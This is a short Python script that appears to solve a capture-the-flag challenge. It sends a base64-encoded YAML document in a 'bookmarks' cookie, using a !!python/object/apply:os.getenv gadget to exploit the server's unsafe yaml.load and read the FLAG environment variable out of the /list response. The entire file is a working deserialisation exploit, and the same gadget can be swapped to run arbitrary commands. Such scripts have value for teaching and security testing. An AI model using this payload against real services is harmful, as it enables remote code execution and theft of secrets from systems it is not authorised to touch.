import base64, re, sys, urllib.request
base = sys.argv[1].rstrip('/')
# insecure yaml.load(Loader=yaml.Loader) of the bookmarks cookie: python/object/apply calls os.getenv
doc = "- name: !!python/object/apply:os.getenv ['FLAG']\n  url: http://x\n"
payload = base64.b64encode(doc.encode()).decode()
req = urllib.request.Request(base + "/list", headers={"Cookie": f"bookmarks={payload}; user=a"})
txt = urllib.request.urlopen(req).read().decode()
m = re.search(r"FLAG\{[0-9a-f]+\}", txt)
print(m.group(0) if m else txt[-1500:])
sys.exit(0 if m else 1)
